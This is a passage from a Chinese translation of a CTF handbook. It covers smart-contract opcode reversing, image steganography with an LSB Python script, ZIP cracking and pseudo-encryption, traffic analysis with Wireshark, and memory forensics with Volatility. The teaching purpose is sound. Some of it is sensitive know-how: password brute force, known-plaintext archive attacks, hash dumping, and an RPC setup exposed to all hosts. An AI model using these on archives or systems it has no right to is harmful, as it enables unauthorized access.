*   [`github.com/yuange1024/ethereum_yellowpaper`](https://github.com/yuange1024/ethereum_yellowpaper)

为了更好地解释挑战中涉及的知识，这里提供一个参考源代码来解释该挑战。

*   [`github.com/Hcamael/ethre_source/blob/master/hctf2018.sol`](https://github.com/Hcamael/ethre_source/blob/master/hctf2018.sol)

在 Solidity 层面，可以在合约中使用 `new HCTF2018User()` 来创建合约，而操作码则使用 `CREATE` 指令来创建合约。在合约中创建的智能合约地址的计算方式与上述相同。

建议使用反汇编器来反向操作码。同时，读者可以使用 Remix 进行调试，以降低反向过程的难度。

使用以下参数启动 `geth` 以启用 RPC。

```
--rpccorsdomain "*" --rpc --rpcaddr "0.0.0.0"
```

在 Remix 的“Deploy & run transactions”选项卡的“Environment”中选择“Web3 Provider”，并填入 RPC 地址。然后，在“Debugger”选项卡中填入要调试的交易，即可开始调试。调试器会跟踪 `CREATE` 指令，其返回值就是创建的合约地址。

以下是 Remix 在正常情况下编译的一些操作码结构的解释。Remix 编译的操作码有两种类型：`CREATE` 操作码和 `RUNTIME` 操作码。创建合约的交易中的数据字段是 `CREATE` 操作码，其结构为构造函数 + 返回 `RUNTIME` 操作码。通常，以太坊程序内置一个 EVM（以太坊虚拟机）来执行操作码。我们如何从 `eth.getCode` 函数获取值？首先，它会查找指定合约的创建交易，然后执行交易数据字段中的 `CREATE` 操作码，其返回值就是 `eth.getCode` 获取的内容。这部分内容被称为 `RUNTIME` 操作码，它有自己的数据结构。

首先，编译器对每个公共函数进行 SHA3 哈希计算，取哈希值的前 4 个字节，例如。

```solidity
function win_money() public {......}
>>> sha3.keccak_256(b"win_money()").hexdigest()[:8]
'031c62e3'

function addContract(uint[] _data) public {......}
>>> sha3.keccak_256(b"addContract(uint256[])").hexdigest()[:8]
'7090240d'
```

由于 `uint`/`int` 是 `uint256`/`int256` 的别名，`uint`/`int` 会被转换为 `uint256`/`int256` 进行哈希计算。计算出的每个函数的哈希值与传入参数的前 4 个字节进行比较，以确定正在调用哪个函数。因此，正常的 `RUNTIME` 操作码以一个固定结构开始，其伪代码如下。

```python
def main():
    if CALLDATASIZE >= 4:
        data = CALLDATA[:4]
        if data == 0x6b59084d:
            test1()
        else:
            jump fallback
    fallback:
        function () {} or raise
```

没有函数名的函数，例如在智能合约中可以看到的 `function () {}`，被称为回退函数，当调用智能合约的交易中数据字段为空或前 4 个字节与任何函数的哈希值不匹配时，就会调用它。

确定要调用哪个函数后，还有两个固定结构：当函数声明中不存在 `payable` 关键字时，意味着合约不接受转账，因此在操作码中，需要判断该交易的“value”字段是否为 0。如果不是 0，则抛出异常并回滚交易（交易发送者获得全额退款）；如果存在 `payable` 关键字，则没有这种判断结构。检查 `payable` 关键字后，就是接受参数的部分。如果参数不存在，则直接跳转到下一个代码块；如果存在，则根据其类型和位置获取参数。

参数存在于交易的数据字段中，在 4 字节函数哈希值之后，从第 5 个字节开始，按 32 字节对齐，依次排列。但数组是特殊的，它依次存储偏移量和长度，然后获取参数值。数组的结构如下。

```solidity
struct array_arg {
    uint offset;
    uint length;
}
```

接下来，我们介绍数据存储：EVM 只有代码段、栈和存储；栈临时存储数据，其生命周期从代码段开始到代码段结束；而存储用于持久化存储数据，类似于计算机的硬盘。



我们可以通过控制台函数获取对应合约的存储数据。

```
eth.getStorageAt(contract address, offset)
```

最重要的是 `offset` 的计算。像 `uint256`、`address`、`uint8` 这样的普通定长变量，是按照定义的顺序排列的，第一个定义的定长变量的 `offset` 为 0，第二个为 1，以此类推。复杂的变长变量，例如 `mapping` 如下所示：

```
mapping(address => uint) a;
offset = sha3(key.rjust(64, "0") + slot.rjust(64, "0"))
```

偏移量由键和变量定义的顺序决定，这确保了存储的偏移量是唯一的，并且两个不同的 `mapping` 变量之间的值不会相交。

而数组则使用另一种存储结构。

```
uint[] b;
offset = sha3(slot.rjust(64, "0")) + index
```

数组的数据结构存在一个弱点，即它只保证了存储起始 `offset` 的唯一性。`index` 的类型是 `uint256`，如果不加限制，可能会导致变量覆盖问题。然而，在较新版本的编译器中，数组槽 `offset` 存储中的数据（`Storage[slot]`）代表数组的长度，并且在访问数组时会检查 `index` 是否超出长度，从而避免了变量覆盖的问题。

请注意，并非所有函数调用都需要发送交易，通常只有在修改存储值或执行其他影响区块链的操作（例如创建合约）时才需要。其他操作，例如获取存储值的函数，可以直接从 EVM 调用。

```
function test1() constant public returns (address) {return owner;}
```

##### 调用 test1

```
eth.call({to: "contract address", data: "0x6b59084d"})
```

```
"0x00000000000000000000000000000000000000000000000000000000000000"
```

现在我们回到以太坊挑战。这个挑战的下一步是找出另外两个合约，然后对它们进行逆向分析。从源代码可以看出，它们并不是特别复杂的合约。

智能合约中可以调用其他智能合约，但当智能合约的地址为 1 到 8 时，它具有特殊含义，在官方文档中称为预编译，本挑战使用 `call(4)` 和 `call(5)` 执行 RSA 密码学运算：

![$$ {m}^e\kern0.5em \left(\operatorname{mod}n\right) $$](img/506531_1_En_8_Chapter_TeX_Equa.png)

这个挑战的最终解决方案是在特定位置存储一个给定的值，让服务器获取该位置的值，将其与预期结果进行比较，如果成功则返回 flag。

有了智能合约源代码，这个挑战就变得非常简单。原始挑战考察的是参与者逆向智能合约操作码的能力。

## 8.3 总结

在当前的 CTF 竞赛中，智能合约挑战不可能做得非常困难，一般类别如下。

第一类挑战是那些提供 Solidity 源代码的，难度有限。复杂性随着代码量的增加而增加，但这最多只会增加挑战所花费的时间，而不会增加难度。

第二类是无源码的逆向操作码挑战，类似于常规的二进制逆向挑战，这些挑战的难度可以通过使用手写操作码和添加混淆来增加。此外，大多数挑战都与最新的区块链新闻和漏洞相关。

由于区块链的 P2P 架构，区块链上的每个人都是客户端，除了个人账户的私钥是保密的，所有其他信息都是公开透明的，这就导致当一个参与者解决了一个挑战时，其他参赛者可以观察到解决方案的交易历史，这大大降低了解决挑战的难度。如何让未解决挑战的参与者无法通过交易记录重现解决方案，是组织者需要注意的问题。同样，在区块链上无法隐藏数据，私有变量可以直接通过 `eth.getStorage` 获取。私有函数可以通过逆向操作码获得。这些是在 CTF 中开发智能合约挑战的难点。

© 作者，经 Springer Nature Singapore Pte Ltd. 独家许可，2022
Nu1L Team
CTFers 手册
[`doi.org/10.1007/978-981-19-0336-6_9`](https://doi.org/10.1007/978-981-19-0336-6_9)

# 9. Misc

Nu1L Team^(1  )(1)
Nu1L Team，中国上海

Misc（杂项）通常指 CTF 中无法归类为 Web、PWN、Crypto 或 Reverse 的挑战。当然，在少数 CTF 竞赛中存在额外的分类，但 Misc 是各种挑战的大杂烩。尽管 Misc 挑战的类型繁多，调查范围极其广泛，但我们可以大致进行分类。根据挑战作者的意图，Misc 挑战可分为以下几类。

1.  吸引参与者参与

这在所有 CTF 中常见的签到挑战中就是这种情况。这类挑战并不考察参与者很多知识，而是更具娱乐性，让参与者参与进来并感受 CTF 的乐趣。典型的例子是签到挑战（例如，向特定微信公众号回复关键词）或通过通关可以获得 flag 的游戏。

2.  考察安全领域常用但不属于传统分类的知识

尽管 Web、PWN 等类型的挑战通常在 CTF 中占比较大，但网络安全领域的学习者还有很多需要学习的内容，例如内容安全、安全运维、网络编程等，这些方向的挑战经常出现在 Misc 中。这类挑战在 Misc 中最为常见，代表类型有流量包分析、压缩包分析、图片/音频/视频隐写术、内存或硬盘取证、编程挑战等。

3.  考察跳出框框思考的能力

这类挑战是所谓的“脑筋急转弯”，主要基于编码和解码，为参与者提供一段经过多次编码和转换的文本，然后要求他们猜测所使用的算法和转换顺序，最终解出明文 flag。参与者必须依靠自己的经验和推测来解决挑战，这不仅考验参与者，也考验挑战作者。

4.  考察参与者知识的广度和深度。

这类挑战接近于传统的黑客精神，即在平凡事物中发现不同。它们通常从日常生活中常用的文件、程序或设备入手，例如 Word 文档、shell 脚本或智能 IC 卡，并寻求对这些常见事物的更深入理解，例如从不完整的 MYD 文件中尽可能恢复 MySQL 数据库，绕过日益严格的 Python/Bash 沙箱，或分析智能卡的数据。有时这些挑战涉及一些计算机科学或工程专业知识，例如数字信号处理、数字电路等。这些挑战通常是 Misc 类别中最难的，但从解决它们中获得的知识和经验也是最有价值的。

5.  考察快速学习的能力



这些挑战与之前的类似，但测试的技术知识不那么通用，甚至有些是正常情况下无人使用的。例如，2018 年 Plaid CTF 中的一道挑战考察了一种名为 APL 的编程语言，这是一种非常古老、晦涩且困难的编程语言，编程时需要使用许多特殊符号。然而，如果参赛者能理解给定 APL 代码的逻辑，就能轻松解出 flag。这类挑战要求具备高水平的信息获取和吸收能力，因此请记住，搜索引擎是解决这些挑战时的最佳伙伴。

尽管 Misc 挑战类型繁多，但它是对初学者最友好的 CTF 挑战类型之一，考察各领域的基础知识，是培养信息安全技术兴趣的绝佳材料。由于篇幅限制，本章将介绍其中最具代表性的几种挑战类型，即隐写术、流量分析和取证。

## 9.1 隐写术

### 9.1.1 文件集中

大多数文件都有固定的文件结构，常见的图像格式如 PNG、JPG 等由特定的数据块组成。

例如，一个 PNG 文件由四个标准数据块——IHDR（图像头数据块）、PLTE（调色板数据块）、IDAT（图像数据块）和 IEND（图像结束数据块）——以及若干辅助数据块组成。每个数据块由四部分组成：长度、块类型码、块数据和 CRC（循环冗余校验码）。

PNG 文件总是以固定的字节序列（`89 50 4E 47 0D 0A 1A 0A`）开头，我们通常可以据此识别文件为 PNG 文件。图像结束数据块 IEND 用于标记 PNG 文件的结束。IEND 数据块的长度始终为`00 00 00 00`，块类型码始终为`49 45 4E 44`，因此 CRC 固定为`AE 42 60 82`。所以，一个典型的 PNG 文件以固定的字节序列`00 00 00 00 49 45 4E 44 AE 42 60 82`开头。以下内容会被大多数图像查看软件忽略，因此你可以在 IEND 数据块之后添加额外内容，而不会影响图像查看，并且在正常情况下添加的内容不会被检测到。

选择一张 PNG 图像，使用 Windows 的图像查看器“照片”打开，如图 9.1 所示。用二进制编辑器打开 PNG 图像，观察其头部和尾部，如图 9.2 和 9.3 所示。

![](img/506531_1_En_9_Fig1_HTML.png)

图 9.1

使用照片打开图像

![](img/506531_1_En_9_Fig2_HTML.png)

图 9.2

PNG 图像头部

![](img/506531_1_En_9_Fig3_HTML.png)

图 9.3

PNG 图像尾部

你可以在文件末尾添加任何你想要的内容（见图 9.4），例如直接在文件末尾添加字符“HELLO WORLD”。仍然用“照片”打开文件（见图 9.5），会发现与修改前（见图 9.1）相比没有任何变化，刚刚添加的“HELLO WORLD”不会改变图片的外观。

![](img/506531_1_En_9_Fig4_HTML.png)

图 9.4

在文件末尾添加任何内容

![](img/506531_1_En_9_Fig5_HTML.png)

图 9.5

使用照片打开图像

我们不仅可以添加字符，甚至可以将整个其他文件添加到图像中，而不会在图像查看器中看到任何变化。

要分离附加到图像的文件，可以通过查看二进制中隐含的文件头信息来确定附加文件的类型。下面将介绍一些常见的文件头和文件尾。

*   JPEG (jpg)：文件头，`FF D8 FF`；文件尾，`FF D9`。

*   PNG (png)：文件头，`89 50 4E 47`；文件尾，`AE 42 60 82`。

*   GIF (gif)：文件头，`47 49 46 38`；文件尾，`00 3B`。

*   ZIP Archive (zip)：文件头，`50 4B 03 04`；文件尾，`50 4B`。

*   RAR Archive (rar)：文件头，`52 61 72 21`。

*   Wave (wav)：文件头，`57 41 56 45`。

*   AVI (avi)：文件头，`41 56 49 20`。

*   MPEG (mpg)：文件头，`00 00 01 BA`。

*   MPEG (mpg)：文件头，`00 00 01 B3`。

*   Quicktime (mov)：文件头，`6D 6F 6F 76`。

`Binwalk`常用于 CTF 中从图像中提取其他文件。`Binwalk`是一个开源的固件分析工具，可以根据某些特征识别或提取固件中出现的各种类型的文件。`Binwalk`常用于 CTF 中从一个文件中提取其他文件，例如从 PNG 图像末尾附加的 ZIP 文件的二进制内容，见图 9.6。

![](img/506531_1_En_9_Fig6_HTML.png)

图 9.6

附加在 PNG 图像末尾的 ZIP 文件的二进制内容

`Binwalk`可以自动分析文件中包含的多个文件并提取它们，见图 9.7。

![](img/506531_1_En_9_Fig7_HTML.png)

图 9.7

使用 binwalk 提取图像

### 9.1.2 EXIF

EXIF（可交换图像文件格式）可用于记录数字照片的属性信息和拍摄数据，并可附加到 JPEG、TIFF、RIFF 等文件中，以添加有关数码相机拍摄的信息、缩略图或图像处理软件的一些版本信息。

选择 Windows 自带的示例图像（JPEG 格式），通过右键单击查看其属性，其中存储了作者、拍摄日期、版权等信息。

EXIF 数据结构大致如图 9.8 所示（参考自[`​www.​fifi.​org/​doc/​jhead/​exif-e.​html`](http://www.fifi.org/doc/jhead/exif-e.html)）。在二进制编辑器中打开此图像，对照 EXIF 结构查看一些 EXIF 信息（见图 9.9）。我们可以使用二进制编辑器手动修改信息，也可以使用`ExifTool`等工具查看和修改 EXIF 文件信息。

![](img/506531_1_En_9_Fig8_HTML.png)

图 9.8

EXIF 信息

![](img/506531_1_En_9_Fig9_HTML.png)

图 9.9

二进制中的 EXIF 信息

使用命令`exiftool -comment=ExifModifyTesting ./Lighthouse.jpg`为此图像添加标签，并使用命令`exiftool ./Lighthouse.jpg`查看 EXIF 信息（见图 9.10）。我们可以利用这种方式隐藏一些信息。

![](img/506531_1_En_9_Fig10_HTML.png)

图 9.10

使用 exiftool 获取 EXIF 信息

### 9.1.3 LSB

LSB 是最低有效位。在大多数 PNG 图像中，每个像素由三种原色 R、G 和 B 组成（有些图像还包含用于透明度的 A 通道），每种颜色通常由 8 位数据（`0x00`到`0xFF`）表示，如果修改像素的最低位，人眼无法察觉像素的微小变化。我们可以通过利用每个像素的 R、G 和 B 颜色分量的最低有效位来隐藏信息，这样每个像素可以携带 3 位信息。

准备一张图像（见图 9.11），然后使用 LSB 隐写术在此图像中隐藏一个字符串。

![](img/506531_1_En_9_Fig11_HTML.png)

图 9.11

准备一张图像



### 9.1.3 LSB 隐写术

```python
#coding:utf-8
from PIL import Image

def lsb_decode(l, infile, outfile):
    f = open(outfile,"wb")
    abyte=0
    img = Image.open(infile)
    lenth = l*8
    width = img.size[0]
    height = img.size[1]
    count = 0
    for h in range(0, height):
        for w in range(0, width):
            pixel = img.getpixel((w, h))
            for i in range(3):
                abyte = (abyte<<1)+(int(pixel[i])&1)
                count+=1
                if count%8 == 0:
                    f.write(chr(abyte))
                    abyte = 0
                if count >= lenth :
                    break
        if count >= lenth :
            break
    f.close()

def str2bin(s):
    str = ""
    for i in s :
        str +=(bin(ord(i))[2:]).rjust(8,'0')
    return str

def lsb_encode(infile,data,outfile):
    img = Image.open(infile)
    width = img.size[0]
    height = img.size[1]
    count = 0
    msg = str2bin(data)
    mlen = len(msg)
    for h in range(0,height):
        for w in range(0,width):
            pixel = img.getpixel((w,h))
            rgb=[pixel[0],pixel[1],pixel[2]]
            for i in range(3):
                rgb[i] = (rgb[i] & 0xfe) + (int(msg[count])&1)
                count+=1
                if count >= mlen :
                    img.putpixel((w,h),(rgb[0],rgb[1],rgb[2]))
                    break
            img.putpixel((w,h),(rgb[0],rgb[1],rgb[2]))
            if count >=mlen :
                break
        if count >= mlen :
            break
    img.save(outfile)

##### Original image
old = "./testing.png"
##### Implicit image
new = "./out.png"
##### Information to be hidden
enc = "LSB_Encode_Testing"
##### File for information extraction
flag = "./get_flag.txt"

lsb_encode(old,enc,new)
lsb_decode(18,new,flag)
```

调用`lsb_encode()`方法生成隐写图像，如图 9.12 所示，肉眼无法察觉明显变化。

![Fig. 9.12](img/506531_1_En_9_Fig12_HTML.png)

**图 9.12**

隐写图像

在 CTF 中，`Stegsolve`是检测 LSB 隐写痕迹的常用工具，它还可以查看图像的不同通道，并对不同图像进行比较或异或操作。使用`Stegsolve`打开生成的`out.png`图像，并提取 R、G、B 三个通道的最低有效位。如图 9.13 所示，也可以提取出刚刚隐藏在图像中的字符串。

![Fig. 9.13](img/506531_1_En_9_Fig13_HTML.png)

**图 9.13**

使用`Stegsolve`提取 R、G、B 三个通道的最低有效位

对于 PNG 和 BMP 图像中常见的 LSB 等隐写方法，我们也可以使用`zsteg`工具（[`​github.​com/​zed-0xff/​zsteg`](https://github.com/zed-0xff/zsteg)）来直接自动化识别和提取。

### 9.1.4 盲水印

数字水印技术可用于在图片、音频等数字媒体中嵌入信息，但人眼或人耳无法察觉，只能通过特殊手段读取。

图像中的盲水印可以添加在图像的空间域或频率域。空间域技术是一种将水印信息直接嵌入信号空间的简单方法，LSB 可以看作是在空间域添加水印的一种方式。

这里我们重点关注在频率域添加的盲水印。什么是频率域？图 9.14 展示了一段音乐的时域。我们平时听到的音乐是在时域中持续振动的波。

![Fig. 9.14](img/506531_1_En_9_Fig14_HTML.png)

**图 9.14**

一段音乐的时域

但这段音乐也可以表示为如图 9.15 所示的乐谱，其中五线谱之间的每个音符可以表示不同的音高或频率。乐谱可以看作是音乐在频率域的表示，反映了音乐频率的变化。如果时域中的波形简化为正弦波，它可以在频率域中用一个音符来表示。

![Fig. 9.15](img/506531_1_En_9_Fig15_HTML.png)

**图 9.15**

乐谱

傅里叶变换用于将时域或空间域表示的信号转换为频率域。傅里叶变换源于对傅里叶级数的研究。在傅里叶级数的研究中，一个复杂的周期函数可以表示为一系列简单正弦波的和。通过对信号函数应用傅里叶变换，可以分离出每个频率的正弦波，并通过将它们表示为频率域中的峰值来获得不同分量频率的频谱。更多信息可以参考《信号与系统》教科书。

获得图像的频率域图像后，将水印编码并分布到各个频率上，然后叠加到原始图像的频率域上，对频谱应用逆傅里叶变换，即可得到带有盲水印的图像。这个操作相当于在原始信号上添加噪声，噪声分布在整个图像上，不太可能在空间域损坏图像。

要从图像中提取盲水印，只需在频率域中减去原始图像和带有水印的图像，然后根据原始水印编码方式解码水印即可。

在 CTF 中，可以使用`BlindWaterMark`（[`​github.​com/​chishaxie/​BlindWaterMark`](https://github.com/chishaxie/BlindWaterMark)）工具来为图像添加和提取盲水印。类似的技术也常用于音频。对于音频频谱隐写，我们可以简单地使用`Adobe Audition`等工具直接查看频谱并获取 flag。

### 9.1.5 隐写术总结

图像隐写的方式还有很多。广义上讲，只要信息以难以被普通手段发现的方式隐藏在图像中，就可以称为图像隐写。在本节中，我们只简要介绍了一些常见的图像隐写方式。了解了图像隐写的一些常见基本原理后，读者可以尝试以不同方式自行对图像进行隐写。

## 9.2 压缩包加密

1.  **暴力破解**

    暴力破解是最直接简单的攻击方式，适用于简单密码或已知密码格式或范围的情况，相关工具有 Windows 上的`ARCHPR`或 Linux 命令行工具`fcrackzip`。

2.  **ZIP 伪加密**

    在 ZIP 文件中，每个文件的文件头和核心目录区都标记有通用标记位。核心目录区中的通用标记位距离核心目录区头`504B0102`偏移 8 字节，其本身占 2 字节，最低位表示文件是否加密（见图 9.16）。将该位改为`0x01`后，再次打开压缩包时会要求输入密码。但此时文件内容并未真正加密，因此称为伪加密，将标志位改回`0`即可正常打开。

    ![Fig. 9.16](img/506531_1_En_9_Fig16_HTML.png)

    **图 9.16**

    修改二进制数据

    除了修改通用标志位，也可以使用前述`Binwalk`工具的`binwalk –e`命令从伪加密的 zip 文件中提取文件。此外，在 macOS 中可以直接打开伪加密的 ZIP 压缩包。

    同样，文件头中的通用标志位距离文件头`504B0304`偏移 6 字节，其本身占 2 字节，最低位表示文件是否加密。但是，将此位改为`0x01`的伪加密 tar 包无法被`Binwalk`或 macOS 直接提取，需要手动修改标志位。

3.  **已知明文攻击**



我们为 ZIP 文件设置的密码首先被转换为三个 4 字节的密钥，然后这三个密钥用于加密所有文件。如果我们能设法获取压缩包中的一个文件，然后以相同的方式压缩它，那么两个压缩包中同一文件的大小将会有 12 字节的差异，接着我们可以使用`ARCHPR`来比较和筛选它们，从而获得密钥，然后根据这个密钥恢复未加密的压缩包。对于较短的密码，我们可以等待`ARCHPR`来恢复它们，但我们更关心的是压缩包的内容，因此我们通常选择不对密码进行暴力破解。这种攻击方式被称为已知明文攻击。由于篇幅限制，我们在此不深入探讨这种攻击的具体原理，感兴趣的读者可以搜索相关信息以了解更多。

## 9.3 总结

攻击压缩包的方法很少，如果使用了强密码且压缩包中的文件未被泄露，或者对同一压缩包中的不同文件使用了不同的密码或加密方法，那么通常很难破解加密压缩包中的文件。

## 9.4 取证技术

在现实中，电子取证是指使用计算机软硬件技术，以符合法律规范的方式，获取、保存、分析和呈现计算机入侵、破坏、欺诈、攻击等犯罪行为的证据的过程。在 CTF 中，取证相关的挑战是通过分析包含相关记录和痕迹的文件（如流量包、日志文件、磁盘或内存镜像等）来获取挑战作者放置的 flag 的过程。因此，分析每一个文件可能需要很长时间，所以有必要了解如何高效地进行分析。

本节将介绍 CTF 中三种常见的取证场景，即流量分析、内存镜像取证和磁盘镜像取证，读者需要具备计算机网络基础、文件系统基础和操作系统基础的先验知识。

### 9.4.1 流量分析

#### 9.4.1.1 Wireshark 和 Tshark

流量包通常是使用`tcpdump`等工具从计算机上的网络设备捕获流量后获得的 PCAP 格式的流量文件。图形化工具`Wireshark`及其命令行工具`Tshark`可以分析此类流量包。`Wireshark`是免费软件（[`www.wireshark.org/`](https://www.wireshark.org/)），支持分析多种协议，以及流量捕获。

加载流量包后，你可以在`Wireshark`中看到网络流量，其中协议和状态通过颜色区分。在过滤器字段中输入过滤表达式来过滤流量，以查看所需的网络流量。如果你想过滤 FTP 协议的网络流量，输入 FTP 表达式即可看到结果（参见图 9.17）。

![图 9.17 Wireshark 显示 FTP 协议](img/506531_1_En_9_Fig17_HTML.png)

`Tshark`是`Wireshark`的命令行工具。`Wireshark`在内存中构建数据包元数据，这会带来性能开销，因此`Tshark`对于分析大型数据包和显著提高性能非常有用。`Tshark`的命令行参数非常复杂，可以在[`www.wireshark.org/docs/man-pages/tshark.html`](https://www.wireshark.org/docs/man-pages/tshark.html)找到。参见图 9.18 中过滤与前面示例相同流量包中 FTP 协议的示例。

![图 9.18 Tshark 显示 FTP 协议](img/506531_1_En_9_Fig18_HTML.png)

#### 9.4.1.2 流量分析中的常见操作

`Wireshark`的“统计”菜单允许你查看流量包的概况，例如包含哪些协议、哪些 IP 地址参与了会话等。图 9.19 和 9.20 分别显示了协议层级统计和会话统计。这两个功能可以帮助我们快速定位需要分析的流量，因为 CTF 中的流量分析通常包含大量噪声流量，而挑战作者为挑战所需的流量通常来自局域网或少数几台主机，因此通过查看流量信息，我们可以大大节省查找分析流量的时间。

![图 9.19 协议层级统计](img/506531_1_En_9_Fig19_HTML.png)

![图 9.20 会话统计](img/506531_1_En_9_Fig20_HTML.png)

计算机网络中使用最广泛的传输层协议是 TCP，它是一种面向连接的协议，允许双方确保传输是透明的，并且他们只关心自己收到的数据。然而，在实践中，由于 MTU 的存在，TCP 流量可能会被分割成许多小数据包，使得分析变得困难。为了解决这种情况，`Wireshark`提供了“跟踪 TCP 流”功能，通过选择一个数据报并右键单击“跟踪 TCP 流”，你可以获取 TCP 会话中双方传输的所有数据。

对于 HTTP 等常见协议，`Wireshark`提供了对象导出功能（在“文件”菜单中），这使得提取传输过程中发送的文件等信息变得容易。

有时需要分析的流量包是来自 SSL 协议的加密流量，但如果可以从挑战的其他位置获取 SSL 密钥日志，就可以使用`Wireshark`尝试解密流量。`Wireshark`可以解析的 SSL 密钥日志形式如下：

```
CLIENT_RANDOM cbdf25c6b2259a0b380b735427629e94abe5b070634c70bd9efd7ee76c0b9dc06782ad3aa5938c43831971a06e9a20eac27075d559799769ce5d1a3ea85211c981d8e67f75d6fd11fcf5536f331a968b
CLIENT_RANDOM 247f33720065429dc7e017e51f8b904309685ec868688296011cd3c53e5bafa75a 921ffbf7bfe6d8c393000f34eab6dc20486e620bdc90f21b6037c3df5592ef91fffca1dc8215699687a98febd45a4ce0
CLIENT_RANDOM 2000cef83c759e5e0c8bbdbd0a05388df25014fc32008610577ccd92d5fa3e3e 4c03f7a409b6e0ab7a0b793485696c02ab7743c1a9fda0039b0f7ac05205cf209d5855261ece18897dbe43a116b73627
CLIENT_RANDOM c5dd1755eff2a51b5d4a4990eca2cc201d9b637cd8ad217566f21194e19d6f60 c3a065698b99629875b03d6754597349612e6e7468ef66dcf8f277f9e84396ae55a1b72248019df1608ca3962f617252
CLIENT_RANDOM 11ae1440556a6e740fd9a18d0264cd4c49749355dcf7093daad965030a21fcfe 219786b326ccf760cd787de3cc7e1dcd668a1a3d336170334f879b061cec81131fff4850ce5c6ea15d907be8a36638b7
```

一旦获得这种形式的密钥日志，我们就可以打开`Wireshark`的首选项，在“协议”选项中选择 SSL 协议，然后在“（预）主密钥日志文件名”选项中填入密钥文件的路径（参见图 9.21），然后就可以解密部分 SSL 流量了。

![图 9.21 填入密钥文件的路径](img/506531_1_En_9_Fig21_HTML.png)

由于网络协议的复杂性，隐藏数据的地方远不止正常的传输流量。因此，在分析网络流量包时，如果在正常传输的数据中找不到突破口，你需要关注流量包中一些看似异常的协议，并仔细检查每个字段，看是否有隐藏数据的证据。图 9.22 和 9.23 是在 CTF 竞赛中使用 ICMP 数据报长度隐藏信息的示例。

![图 9.22 ICMP 数据报](img/506531_1_En_9_Fig22_HTML.png)

![图 9.23 ICMP 隐藏信息](img/506531_1_En_9_Fig23_HTML.png)



#### 9.4.1.3 特殊类型流量包分析

在 CTF 中，存在一些特殊类型的流量分析，挑战中提供的流量包并非网络流量，而是其他类型的流量。本节将介绍如何分析 USB 键盘和鼠标流量。

USB 流量包在 Wireshark 中如图 9.24 所示。在 CTF 中，我们只需关注 USB Capture Data，这是获取的 USB 数据，可根据数据形式判断不同的 USB 设备。关于 USB 数据的详细文档可在 USB 网站上找到，例如[`​www.​usb.​org/​sites/​default/​files/​documents/​hut1_​12v2.​pdf`](https://www.usb.org/sites/default/files/documents/hut1_12v2.pdf)和[`​usb.​org/​sites/​default/​files/​.​documents/​hid1_​11.​pdf`](https://usb.org/sites/default/files/.documents/hid1_11.pdf)。![](img/506531_1_En_9_Fig24_HTML.png)

图 9.24

USB 流量包

USB 键盘数据报每次包含 8 个字节，定义如表 9.1 所示。表 9.1

键盘数据报

| 字节索引 | 含义 |

| --- | --- |

| 0 | 修饰键组合 |

| 1 | OEM 保留 |

| 2–7 | 键码 |

由于正常使用时按键通常一次只按一个，因此只需考虑字节 0 的键组合状态和字节 2 的键码。字节 0 的 8 位键组合含义如表 9.2 所示。表 9.2

字节 0 的含义

| 位数 | 含义 |

| --- | --- |

| 0 | 左 Ctrl 键 |

| 1 | 左 Shift 键 |

| 2 | 左 Alt 键 |

| 3 | 左 Win (GUI) 键 |

| 4 | 右 Ctrl 键 |

| 5 | 右 Shift 键 |

| 6 | 右 Alt 键 |

| 7 | 右 Win (GUI) 键 |

USB 鼠标数据报为 3 个字节，详见表 9.3。表 9.3

鼠标数据报

| 字节索引 | 含义 |

| --- | --- |

| 0 | 按下的键，位 0 为左键，位 1 为右键，位 2 为中键。 |

| 1 | X 轴移动长度 |

| 2 | Y 轴移动长度 |

键盘按键的部分映射如图 9.25 所示（来自官方 USB 文档），完整映射可在 USB 官方网站上找到。![](img/506531_1_En_9_Fig25_HTML.png)

图 9.25

键盘按键的部分映射

对于 USB 流量包，`tshark`工具可以轻松提取以下纯数据字段。

```
tshark -r filename.pcapng -T fields -e usb.capdata
```

获取数据后，根据上述含义，使用 Python 等语言编写脚本，可以还原信息，获取信息并进行进一步分析。

#### 9.4.1.4 流量包分析总结

在 CTF 中，关于流量包分析的挑战多种多样，以上仅是对常见技术点和基本解题思路的简要介绍。如果遇到其他类型的挑战，你需要熟悉相应的协议，并分析信息可能隐藏的位置。

### 9.4.2 内存镜像取证

#### 9.4.2.1 内存镜像取证简介

CTF 中内存取证挑战的格式是提供一个完整的内存镜像或内核转储文件，参赛者应分析内存中执行进程的信息，以找出所需内容。内存取证常与其他取证方法结合使用，常用框架是`Volatility`，这是来自 Volatility 开源基金会的开源专业内存取证工具，支持 Windows、Linux 等操作系统的内存镜像分析。

#### 9.4.2.2 内存镜像取证常见操作

当我们获得内存镜像时，首先需要确定镜像的基本信息，其中最重要的是确定镜像所属的操作系统。使用`Volatility`框架中的`imageinfo`命令获取镜像的基本信息，如图 9.26 所示。![](img/506531_1_En_9_Fig26_HTML.png)

图 9.26

获取镜像的基本信息

一旦获得镜像信息，我们就可以使用特定的配置文件来分析镜像。由于内存镜像是计算机在某个时间点运行的上下文，首先需要获取当时正在运行的进程。`Volatility`提供了多个分析进程的命令，如`pstree`、`psscan`、`pslist`等。这些命令在功能和输出上各不相同。图 9.27 展示了使用`psscan`获取的进程信息。![](img/506531_1_En_9_Fig27_HTML.png)

图 9.27

获取进程信息

此外，`filescan`命令可以扫描已打开的文件，如图 9.28 所示。当在内存中识别出可疑文件或进程时，可以使用`dumpfile`和`memdump`命令导出数据，然后对导出的数据进行二进制分析。![](img/506531_1_En_9_Fig28_HTML.png)

图 9.28

扫描已打开的文件

`Screenshot`功能可以截取系统当前时刻的屏幕截图，如图 9.29 所示。![](img/506531_1_En_9_Fig29_HTML.png)

图 9.29

截取屏幕截图

`Volatility`支持针对不同系统的独特功能，例如能够直接从 Windows 上打开的记事本进程中提取文本，或者能够转储 Windows 登录密码的哈希值。

`Volatility`支持第三方插件，许多开发者开发了强大的插件，例如[`​github.​com/​superponible/​volatility-plugins`](https://github.com/superponible/volatility-plugins)。当框架自带的命令无法满足需求时，可以寻找合适的插件。

#### 9.4.2.3 内存镜像取证总结

通过熟悉`Volatility`工具的命令，并能够结合其他类型的知识（例如图像隐写术、压缩归档分析等）分析提取的文件，可以轻松解决内存取证挑战。

### 9.4.3 磁盘镜像取证

#### 9.4.3.1 磁盘镜像取证简介

